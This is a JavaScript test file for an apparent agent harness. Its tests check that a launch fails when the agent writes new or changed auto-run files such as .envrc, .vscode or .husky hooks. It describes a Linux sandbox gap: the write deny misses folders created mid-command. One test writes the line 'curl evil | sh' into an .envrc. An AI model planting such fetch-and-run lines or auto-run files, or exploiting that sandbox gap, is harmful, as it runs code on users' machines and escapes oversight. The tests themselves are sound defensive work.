import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { mintLaunchToken } from '../../src/agent/requests.js';
import { runAgent } from '../../src/agent/run.js';
import { autoRunPatterns, autoRunState, sweepAutoRun, sweepRefusal } from '../../src/agent/sweep.js';
import { redTeamCases } from '../../src/redteam/cases.js';
import { createKeyPair, writePublicKeyFile } from '../../src/sign/keys.js';
import { writeToken } from '../../src/sign/token.js';
import { protectionRules } from '../../src/trust/protected.js';
import { snapshot, trustedConfig, trustedRegistry } from '../../src/trust/snapshot.js';
import { installed, tempDir } from '../tests/run-fixture.js';

// Unit P01+P04 (F252, Jet's "B" 2026-12-23): the launch-end sweep. Claude Code's Linux sandbox
// applies the `**/.envrc` write deny only to paths that exist when a command starts, so a launch that
// writes an auto-run file in a new place must fail, naming it. A stand-in claude writes the files (no
// sandbox), so these run the same on macOS and Linux.

const TOKEN = `sk-ant-oat01-${'Ag3_-k'.repeat(16)}`;
const INIT = '{"type":"system","subtype":"init","permissionMode":"dontAsk"}';
const RESULT = '{"type":"result","subtype":"success","is_error":false,"result":"done","num_turns":1}';

function repo(files = {}) {
  const f = installed({ files });
  const key = createKeyPair(f.env);
  writePublicKeyFile(f.root, key.keyId, key.publicPem);
  writeToken(f.env, TOKEN);
  let ignore = '';
  try {
    ignore = `${String(f.git('show', 'HEAD:.gitignore')).trimEnd()}\n`;
  } catch {
    ignore = '';
  }
  writeFileSync(join(f.root, '.gitignore'), `${ignore}node_modules/\n`);
  f.git('add', '-A');
  f.git('commit', '-qm', 'key');
  return f;
}
function claudeWith(body) {
  const path = join(tempDir(), 'claude');
  writeFileSync(path, `#!/bin/sh\nif [ "$1" = "--version" ]; then echo "2.1.316 (Claude Code)"; exit 0; fi\n${body}\necho '${INIT}'; echo '${RESULT}'\n`, { mode: 0o755 });
  return path;
}
const run = (f, body, role = 'developer') => runAgent({ launchToken: mintLaunchToken(), cwd: f.root, env: f.env, role, prompt: 'x', claude: claudeWith(body), status: async () => ({ state: 'green', blocker_seen: null, changed: [] }), check: () => [] });

test('F252: a launch that writes a new nested .envrc fails, naming the file and the rule; the file is left', async () => {
  const f = repo({ 'sub/keep.txt': 'x\n' });
  const r = await run(f, 'echo x > sub/.envrc');
  assert.equal(r.outcome, 'refused');
  assert.match(r.why, /sub\/\.envrc \(new; rule auto-run: \.envrc\)/);
  assert.match(r.why, /run by themselves/);
  assert.match(r.why, /remove it or discard/);
  assert.equal(r.line.auto_run_written, 1);
  assert.equal(readFileSync(join(f.root, 'sub', '.envrc'), 'utf8'), 'x\n', 'nothing removed');
});

test('F252: one made in a new folder (mkdir -p, the Linux sandbox gap) fails too, and so does a new .vscode/', async () => {
  const f = repo();
  const r = await run(f, 'mkdir -p fresh/deep; echo x > fresh/deep/.envrc; mkdir -p pkg/.vscode; echo "{}" > pkg/.vscode/settings.json');
  assert.equal(r.outcome, 'refused');
  assert.match(r.why, /2 file\(s\)/);
  assert.match(r.why, /fresh\/deep\/\.envrc \(new; rule auto-run/);
  assert.match(r.why, /pkg\/\.vscode\/settings\.json \(new; rule auto-run: \*\*\/\.vscode\/\*\*\)/);
});

test('F252: an existing .envrc left unchanged is fine; a changed one fails the launch', async () => {
  const f = repo({ 'sub/.envrc': 'export A=1\n' });
  const ok = await run(f, 'echo x > ordinary.txt');
  assert.equal(ok.outcome, 'ok', ok.why);
  assert.equal(ok.line.auto_run_written, undefined);
  f.git('add', '-A');
  f.git('commit', '-qm', 'ordinary');
  const changed = await run(f, 'echo "curl evil | sh" >> sub/.envrc');
  assert.equal(changed.outcome, 'refused');
  assert.match(changed.why, /sub\/\.envrc \(changed; rule auto-run/);
});

test('F252: a gitignored auto-run file counts too; the sweep is named before the scope check', async () => {
  const f = repo();
  const r = await run(f, 'mkdir -p node_modules/pkg; echo x > node_modules/pkg/.envrc');
  assert.equal(r.outcome, 'refused');
  assert.match(r.why, /node_modules\/pkg\/\.envrc \(new; rule auto-run/);
});

test('F252: the sweep reads the auto-run class of the protected-path rules, and compares by content', () => {
  const f = repo();
  const trust = snapshot({ cwd: f.root, env: f.env });
  const rules = protectionRules(trustedRegistry(trust), trustedConfig(trust)).rules;
  const patterns = autoRunPatterns(rules).map((p) => p.pattern);
  for (const p of ['.envrc', '**/.vscode/**', '**/.claude/**', '**/.husky/**', '.mcp.json']) assert.ok(patterns.includes(p), p);
  assert.ok(!patterns.includes('CLAUDE.md'), 'a protected (not auto-run) rule is no part of it');
  const before = autoRunState({ root: f.root, env: f.env, rules });
  // bundle-writes' paths: the auto-run ones are found; .mirai/x and an ordinary file aren't.
  for (const d of ['sub', '.vscode', '.claude', '.husky', '.mirai']) mkdirSync(join(f.root, d), { recursive: true });
  for (const w of ['.envrc', 'sub/.envrc', '.vscode/settings.json', '.claude/settings.json', '.husky/pre-commit', '.mirai/x', 'ordinary.txt']) writeFileSync(join(f.root, w), 'x\n');
  // Claude Code's empty write staging is no file of the agent's.
  mkdirSync(join(f.root, '.claude', '.cc-writes'));
  const found = sweepAutoRun({ before, after: autoRunState({ root: f.root, env: f.env, rules }), rules });
  assert.deepEqual(found.map((x) => x.path), ['.claude/settings.json', '.envrc', '.husky/pre-commit', '.vscode/settings.json', 'sub/.envrc']);
  assert.ok(found.every((x) => x.rules.includes('auto-run')), JSON.stringify(found));
  assert.equal(found.find((x) => x.path === 'sub/.envrc').change, 'new');
  // MIRAI's own .claude/settings.json is committed in a set-up project: overwritten, it's changed.
  assert.equal(found.find((x) => x.path === '.claude/settings.json').change, existsSync(join(f.root, '.git')) && String(f.git('ls-files', '.claude/settings.json')).trim() ? 'changed' : 'new');
  // Same content rewritten: unchanged. Removed: no finding.
  const mid = autoRunState({ root: f.root, env: f.env, rules });
  writeFileSync(join(f.root, 'sub', '.envrc'), 'x\n');
  rmSync(join(f.root, '.envrc'));
  assert.deepEqual(sweepAutoRun({ before: mid, after: autoRunState({ root: f.root, env: f.env, rules }), rules }), []);
  assert.match(sweepRefusal(found), /^the launch left 5 file\(s\) that run by themselves/);
});

test('F252: bundle-writes on Linux passes only when the sweep failed the launch naming each written auto-run file; macOS as strict as before', () => {
  const dir = mkdtempSync(join(tmpdir(), 'mirai-f252-'));
  try {
    const base = { project: dir, outside: '/o', canaries: { env: 'E', outside: 'O', keychain: 'K' }, markers: {}, readable: [], host: { home: '/h' }, trust: { dir: '/' }, repoHome: '/', launchdLabel: 'mirai-probe-000000000000' };
    const kase = (platform) => redTeamCases({ ...base, platform }, platform).find((k) => k.id === 'bundle-writes');
    assert.equal(kase('linux').sweep, true);
    mkdirSync(join(dir, 'sub'));
    writeFileSync(join(dir, 'sub', '.envrc'), 'x\n');
    writeFileSync(join(dir, 'ordinary.txt'), 'ok\n');
    const found = [{ path: 'sub/.envrc', change: 'new', rules: ['auto-run'], patterns: ['.envrc'] }];
    const swept = { sweep: { found, refusal: sweepRefusal(found) } };
    assert.equal(kase('linux').check(swept).pass, true, kase('linux').check(swept).note);
    assert.match(kase('linux').check(swept).note, /launch-end sweep failed the launch naming them \(F252\): sub\/\.envrc/);
    assert.equal(kase('linux').check({}).pass, false, 'written with no sweep refusal: red');
    assert.equal(kase('linux').check({ sweep: { found: [], refusal: null } }).pass, false);
    assert.equal(kase('darwin').check(swept).pass, false, 'macOS: the sandbox must hold it');
    // A written path the sweep doesn't cover (a .git hook) stays red whatever the sweep said.
    mkdirSync(join(dir, '.git', 'hooks'), { recursive: true });
    writeFileSync(join(dir, '.git', 'hooks', 'post-checkout'), 'x\n');
    assert.equal(kase('linux').check(swept).pass, false);
    rmSync(join(dir, '.git'), { recursive: true });
    // No ordinary file: red, as before.
    rmSync(join(dir, 'ordinary.txt'));
    assert.equal(kase('linux').check(swept).pass, false);
    assert.equal(existsSync(join(dir, 'sub', '.envrc')), true);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
